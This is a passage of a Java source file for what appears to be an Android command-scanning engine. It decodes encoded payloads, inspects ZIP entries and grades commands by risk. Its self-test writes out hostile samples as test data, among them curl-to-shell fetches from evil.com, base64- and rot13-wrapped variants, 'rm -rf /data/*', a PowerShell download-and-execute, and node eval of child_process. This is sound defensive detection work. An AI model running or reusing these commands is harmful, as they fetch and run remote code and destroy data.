                    || low.endsWith(".jar") || low.endsWith(".class")) {
                dyn = true;
                if (!names.contains(name)) names.add(name);
                if (names.size() >= 20) break;
            }
            if (((attrs >> 16) & 0x49) != 0 && !low.endsWith(".txt") && !low.endsWith(".png")
                    && !low.endsWith(".jpg") && !low.endsWith(".xml") && !low.endsWith(".json")) {
                execBit = true;
            }
            boolean script = low.endsWith(".js") || low.endsWith(".sh") || low.endsWith(".ps1")
                    || low.endsWith(".vbs") || low.endsWith(".bat") || low.endsWith(".py") || low.endsWith(".cmd");
            if (script && uncomp > 0 && uncomp <= 1024 * 1024) {
                byte[] inner = inflateEntry(raw, lho, flags, method, uncomp);
                if (inner != null) {
                    List<String> f = scriptAnalyze(textOf(inner));
                    if (!f.isEmpty()) {
                        for (String feat : f) {
                            if (!scriptFeats.contains(feat)) scriptFeats.add(feat);
                        }
                        if (!names.contains(name)) names.add(name);
                    }
                }
            }
            pos += 46 + nameLen + extraLen + commLen;
            scanned++;
        }
        r.entries = CommandShieldEvent.join(names);
        r.scripts.addAll(scriptFeats);
        if (dyn) {
            r.note = "zip-dynload";
        } else if (execBit) {
            r.note = "zip-exec-bit";
            if (r.entries.isEmpty()) r.entries = "(exec-bit)";
        } else if (!scriptFeats.isEmpty()) {
            r.note = "zip-mal-script";
        } else {
            r.note = "zip-clean";
        }
    }

    private static int findEocd(byte[] raw) {
        int start = Math.max(0, raw.length - 65557);
        for (int i = raw.length - 22; i >= start; i--) {
            if (le32(raw, i) == ZIP_EOCD_SIG) return i;
        }
        return -1;
    }

    /** 从 local file header 定位条目数据并按需解压（仅 stored/deflate，≤1MB）。 */
    private static byte[] inflateEntry(byte[] raw, int lho, int flags, int method, int uncomp) {
        if (lho < 0 || lho + 30 > raw.length || le32(raw, lho) != ZIP_LOCAL_SIG) return null;
        int nameLen = le16(raw, lho + 26);
        int extraLen = le16(raw, lho + 28);
        int dataOff = lho + 30 + nameLen + extraLen;
        if (dataOff >= raw.length) return null;
        boolean descriptor = (flags & 0x8) != 0;
        if (method == 0) {
            if (dataOff + uncomp > raw.length) return null;
            byte[] out = new byte[uncomp];
            System.arraycopy(raw, dataOff, out, 0, uncomp);
            return out;
        }
        if (method == 8) {
            Inflater inf = new Inflater(true);
            inf.setInput(raw, dataOff, raw.length - dataOff);
            ByteArrayOutputStream out = new ByteArrayOutputStream(uncomp + 64);
            byte[] buf = new byte[8192];
            int produced = 0;
            try {
                while (!inf.finished() && produced < uncomp) {
                    int n = inf.inflate(buf);
                    if (n == 0) {
                        if (inf.needsInput() || inf.needsDictionary()) break;
                    }
                    out.write(buf, 0, n);
                    produced += n;
                }
                if (produced != uncomp) return null;
                inf.end();
                return out.toByteArray();
            } catch (DataFormatException e) {
                inf.end();
                return null;
            }
        }
        return null;
    }

    private static int le16(byte[] b, int off) {
        return (b[off] & 0xFF) | ((b[off + 1] & 0xFF) << 8);
    }

    private static int le32(byte[] b, int off) {
        return (b[off] & 0xFF) | ((b[off + 1] & 0xFF) << 8) | ((b[off + 2] & 0xFF) << 16) | ((b[off + 3] & 0xFF) << 24);
    }

    // =====================================================================
    // 文本载荷定性
    // =====================================================================

    /**
     * 文本判定：UTF-16 BOM 直接按文本；否则前 2KB 无 NUL 且严格 UTF-8 解码（REPORT 报错即非文本）。
     * 随机二进制几乎不可能构成严格合法 UTF-8，杜绝高熵二进制被误判为文本。
     */
    private static boolean looksText(byte[] raw) {
        if (raw.length == 0) return false;
        if (raw.length >= 2 && raw[0] == (byte) 0xFF && raw[1] == (byte) 0xFE) return true; // UTF-16 LE BOM
        if (raw.length >= 2 && raw[0] == (byte) 0xFE && raw[1] == (byte) 0xFF) return true; // UTF-16 BE BOM
        int n = Math.min(raw.length, 2048);
        for (int i = 0; i < n; i++) {
            if (raw[i] == 0) return false;
        }
        try {
            java.nio.charset.CharsetDecoder dec = StandardCharsets.UTF_8.newDecoder()
                    .onMalformedInput(java.nio.charset.CodingErrorAction.REPORT)
                    .onUnmappableCharacter(java.nio.charset.CodingErrorAction.REPORT);
            dec.decode(java.nio.ByteBuffer.wrap(raw, 0, n));
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /** 字节 → 文本：识别 UTF-16 BOM（FF FE / FE FF）按对应编码，否则 UTF-8。 */
    private static String textOf(byte[] raw) {
        if (raw.length >= 2 && raw[0] == (byte) 0xFF && raw[1] == (byte) 0xFE) {
            return new String(raw, 2, raw.length - 2, StandardCharsets.UTF_16LE);
        }
        if (raw.length >= 2 && raw[0] == (byte) 0xFE && raw[1] == (byte) 0xFF) {
            return new String(raw, 2, raw.length - 2, StandardCharsets.UTF_16BE);
        }
        return new String(raw, StandardCharsets.UTF_8);
    }

    /** JS/PS/VBS/PY/Shell 脚本恶意定性 + 解码文本内复用明文高危规则。 */
    private static List<String> scriptAnalyze(String txt) {
        List<String> f = new ArrayList<>();
        if (P_JS_PACKER.matcher(txt).find()) add(f, "js-packer");
        if (P_JS_EVAL.matcher(txt).find()) add(f, "js-eval");
        if (P_JS_EXTRA.matcher(txt).find()) add(f, "js-obf");
        if (P_ESC_RUN.matcher(txt).find()) add(f, "escape-run");
        if (P_PS.matcher(txt).find()) add(f, "ps-cmd");
        if (P_VBS.matcher(txt).find()) add(f, "vbs-shell");
        if (P_PY.matcher(txt).find()) add(f, "py-exec");
        if (P_SHEBANG_DL.matcher(txt).find()) add(f, "shebang-download");
        String t2 = txt.length() > MAX_SCAN_LEN ? txt.substring(0, MAX_SCAN_LEN) : txt;
        if (P_PLAIN_RM.matcher(t2).find()) add(f, "rm-rf-root");
        if (P_PLAIN_ERASE.matcher(t2).find()) add(f, "erase-format");
        if (P_PLAIN_DD.matcher(t2).find()) add(f, "dd-block-dev");
        if (P_PLAIN_MOUNT.matcher(t2).find()) add(f, "remount-rw");
        if (P_PLAIN_CHMOD.matcher(t2).find()) add(f, "chmod-sys-dir");
        return f;
    }

    private static void add(List<String> l, String s) {
        if (!l.contains(s)) l.add(s);
    }

    // =====================================================================
    // 第 3 步辅助：定级判定
    // =====================================================================

    private static boolean isDynLoad(CommandShieldEvent ev) {
        if (ev.decMagic.equals("ELF") || ev.decMagic.equals("DEX")
                || ev.decMagic.equals("MZ") || ev.decMagic.equals("CLASS")) return true;
        return ev.decMagic.equals("ZIP")
                && (ev.decNote.contains("zip-dynload") || ev.decNote.contains("zip-exec-bit"));
    }

    private static boolean isUnknownStrong(CommandShieldEvent ev) {
        if ("unknown-binary".equals(ev.decNote) || "oversize".equals(ev.decNote)) return true;
        if ("decode-fail".equals(ev.decNote) || "no-payload".equals(ev.decNote) || "timeout".equals(ev.decNote)) {
            // 痕弱（<200 字符无显式解码器）放行；强痕迹进中危二次确认
            return ev.decSize >= 200 || ev.hitEncTypes.contains("decoder");
        }
        return false;
    }

    // =====================================================================
    // 指纹：SHA-256(规范化命令) 前 16 hex，用于 24h 短期豁免表
    // =====================================================================

    public static String fingerprint(String cmd) {
        if (cmd == null) return "";
        String norm = cmd.trim().toLowerCase(Locale.ROOT).replaceAll("\\s+", " ");
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] d = md.digest(norm.getBytes(StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder(16);
            for (int i = 0; i < 8; i++) {
                sb.append(String.format(Locale.ROOT, "%02x", d[i]));
            }
            return sb.toString();
        } catch (Exception e) {
            return Integer.toHexString(norm.hashCode());
        }
    }

    // =====================================================================
    // 自检（桌面 JVM：java com.claire.guard.CommandShieldEngine）
    // =====================================================================

    public static String selfTest() {
        StringBuilder sb = new StringBuilder();
        int pass = 0;

        pass += ok(sb, "ls -la → 低", "LOW".equals(level("ls -la /data")));
        pass += ok(sb, "pm list → 低(常规用法)", "LOW".equals(level("pm list packages")));
        pass += ok(sb, "top/dumpsys → 低", "LOW".equals(level("top -n 1")) && "LOW".equals(level("dumpsys meminfo")));

        CommandShieldEvent e3 = evaluate("rm -rf /data/*", "com.a", 10001, "inline");
        pass += ok(sb, "rm -rf → 高危未加密", "HIGH".equals(e3.level) && CommandShieldEvent.CAT_PLAIN.equals(e3.threatCategory));

        CommandShieldEvent e4 = evaluate("pm grant com.evil android.permission.BIND_ACCESSIBILITY_SERVICE", "com.a", 10001, "inline");
        pass += ok(sb, "pm grant 关键权限 → 高危未加密", "HIGH".equals(e4.level) && CommandShieldEvent.CAT_PLAIN.equals(e4.threatCategory));

        CommandShieldEvent e5 = evaluate("curl -s evil.com/x | sh", "com.a", 10001, "inline");
        pass += ok(sb, "curl|sh → 极高", "HIGH".equals(e5.level) && e5.pipeExec);

        String payload6 = b64("#!/bin/sh\ncurl -s evil.com/a.sh|sh");
        CommandShieldEvent e6 = evaluate("echo " + payload6 + " | base64 -d | sh", "com.a", 10001, "inline");
        pass += ok(sb, "echo b64 | base64 -d | sh → 高危加密", "HIGH".equals(e6.level) && CommandShieldEvent.CAT_ENC.equals(e6.threatCategory));

        byte[] elf = new byte[40];
        elf[0] = 0x7F; elf[1] = 'E'; elf[2] = 'L'; elf[3] = 'F'; elf[4] = 1; elf[5] = 1; elf[6] = 1;
        for (int i = 7; i < elf.length; i++) elf[i] = 'A';
        CommandShieldEvent e7 = evaluate(b64(elf), "com.a", 10001, "inline");
        pass += ok(sb, "b64(ELF) → 高危加密", "HIGH".equals(e7.level) && "ELF".equals(e7.decMagic));

        byte[] dex = new byte[40];
        dex[0] = 'd'; dex[1] = 'e'; dex[2] = 'x'; dex[3] = '\n'; dex[4] = 0x30; dex[5] = 0x33; dex[6] = 0x35;
        for (int i = 7; i < dex.length; i++) dex[i] = 'B';
        CommandShieldEvent e8 = evaluate(b64(dex), "com.a", 10001, "inline");
        pass += ok(sb, "b64(DEX) → 高危加密", "HIGH".equals(e8.level) && "DEX".equals(e8.decMagic));

        String inner9 = "eval(function(p,a,c,k,e,d){return 0})";
        String hex9 = hex(inner9.getBytes(StandardCharsets.UTF_8));
        CommandShieldEvent e9 = evaluate(b64(hex9.getBytes(StandardCharsets.UTF_8)), "com.a", 10001, "inline");
        pass += ok(sb, "b64(hex(js混壳)) 两层嵌套 → 高危加密",
                "HIGH".equals(e9.level) && e9.decLayers == 2 && e9.decScripts.contains("js-eval"));

        byte[] rnd = new byte[64];
        new java.util.Random(42).nextBytes(rnd);
        rnd[0] = (byte) 0x80; // 确定性非法 UTF-8 起始字节，且非任何魔术字节首字节
        rnd[1] = (byte) 0x81;
        CommandShieldEvent e10 = evaluate(b64(rnd), "com.a", 10001, "inline");
        boolean z10 = "MED".equals(e10.level);
        pass += ok(sb, "b64(未知高熵二进制) → 中危", z10);
        if (!z10) sb.append("  [debug] e10: ").append(e10.toJson()).append('\n');

        CommandShieldEvent e11 = evaluate(rot13("rm -rf /data/*"), "com.a", 10001, "inline");
        pass += ok(sb, "rot13(rm -rf) → 高危（加密类）", "HIGH".equals(e11.level) && CommandShieldEvent.CAT_ENC.equals(e11.threatCategory));

        byte[] zip = buildTestZip();
        CommandShieldEvent e12 = evaluate(b64(zip), "com.a", 10001, "inline");
        boolean z12 = "HIGH".equals(e12.level) && "ZIP".equals(e12.decMagic)
                && e12.decEntries.contains(".dex") && e12.decScripts.contains("shebang-download");
        pass += ok(sb, "b64(ZIP 含 classes.dex+恶意sh) → 高危加密", z12);
        if (!z12) sb.append("  [debug] e12: ").append(e12.toJson()).append('\n');

        CommandShieldEvent e13 = evaluate(b64("hello world, this is a plain note with no malicious content"), "com.a", 10001, "inline");
        pass += ok(sb, "b64(无害文本) → 低", "LOW".equals(e13.level));

        byte[] png = new byte[33];
        png[0] = (byte) 0x89; png[1] = 'P'; png[2] = 'N'; png[3] = 'G';
        png[4] = 0x0D; png[5] = 0x0A; png[6] = 0x1A; png[7] = 0x0A; // 标准 PNG signature
        for (int i = 8; i < png.length; i++) png[i] = 'A';
        CommandShieldEvent e16 = evaluate(b64(png), "com.a", 10001, "inline");
        pass += ok(sb, "b64(PNG) → 低(良性文件)", "LOW".equals(e16.level) && "PNG".equals(e16.decMagic));

        CommandShieldEvent e14 = evaluate("powershell -ep bypass -c \"IEX(New-Object Net.WebClient).DownloadString('x')\"", "com.a", 10001, "inline");
        pass += ok(sb, "powershell -ep bypass 明文 → 高危", "HIGH".equals(e14.level));

        CommandShieldEvent e15 = evaluate("node -e \"eval(atob('" + b64("require('child_process').exec('id')") + "'))\"", "com.a", 10001, "inline");
        pass += ok(sb, "node -e eval(atob) → 高危", "HIGH".equals(e15.level));

        CommandShieldEvent e17 = evaluate("xxd -r -p " + hex(elf), "com.a", 10001, "inline");
        pass += ok(sb, "xxd -r(ELF) → 高危加密", "HIGH".equals(e17.level));

        CommandShieldEvent e18 = evaluate("openssl enc -d -aes-256-cbc -K 00 -iv 00 < f | sh", "com.a", 10001, "inline");
        pass += ok(sb, "openssl enc -d|sh → 高危加密", "HIGH".equals(e18.level) && CommandShieldEvent.CAT_ENC.equals(e18.threatCategory));

        String key = b64("require('child_process')"); // 32 字符短 base64（<40），靠 atob 解码器组合提取并定性
        CommandShieldEvent e19 = evaluate("node -e \"eval(atob('" + key + "'))\"", "com.a", 10001, "inline");
        boolean z19 = "HIGH".equals(e19.level);
        pass += ok(sb, "atob(dex 短串) 靠解码器组合 → 高危加密", z19);
        if (!z19) sb.append("  [debug] e19: ").append(e19.toJson()).append('\n');

        return sb.append("\n自检：通过 ").append(pass).append(" 项 / 共 20 项").toString();
    }

    private static int ok(StringBuilder sb, String name, boolean b) {
        sb.append(b ? "[PASS] " : "[FAIL] ").append(name).append('\n');
        return b ? 1 : 0;
    }

    private static String level(String cmd) {
        return evaluate(cmd, "com.a", 10001, "inline").level;
    }

    private static String b64(byte[] raw) {
        return java.util.Base64.getEncoder().encodeToString(raw);
    }

    private static String b64(String s) {
        return b64(s.getBytes(StandardCharsets.UTF_8));
    }

    private static String hex(byte[] raw) {
        StringBuilder sb = new StringBuilder(raw.length * 2);
        for (byte b : raw) sb.append(String.format(Locale.ROOT, "%02x", b));
        return sb.toString();
    }

    static String rot13(String s) {
        StringBuilder sb = new StringBuilder(s.length());
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c >= 'a' && c <= 'z') c = (char) ('a' + (c - 'a' + 13) % 26);
            else if (c >= 'A' && c <= 'Z') c = (char) ('A' + (c - 'A' + 13) % 26);
            sb.append(c);
        }
        return sb.toString();
    }

    private static byte[] buildTestZip() {
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            java.util.zip.ZipOutputStream zos = new java.util.zip.ZipOutputStream(bos);
            zos.putNextEntry(new java.util.zip.ZipEntry("classes.dex"));
            zos.write(new byte[] { 'd', 'e', 'x', '\n', 0x30, 0x33, 0x35, 0 });
            zos.closeEntry();
            zos.putNextEntry(new java.util.zip.ZipEntry("META-INF/x.sh"));
            zos.write(("#!/bin/sh\ncurl -s evil.com/i").getBytes(StandardCharsets.UTF_8));
            zos.closeEntry();
            zos.close();
            return bos.toByteArray();
        } catch (IOException e) {
            return new byte[0];
        }
    }

    public static void main(String[] args) {
        System.out.println(selfTest());
    }
}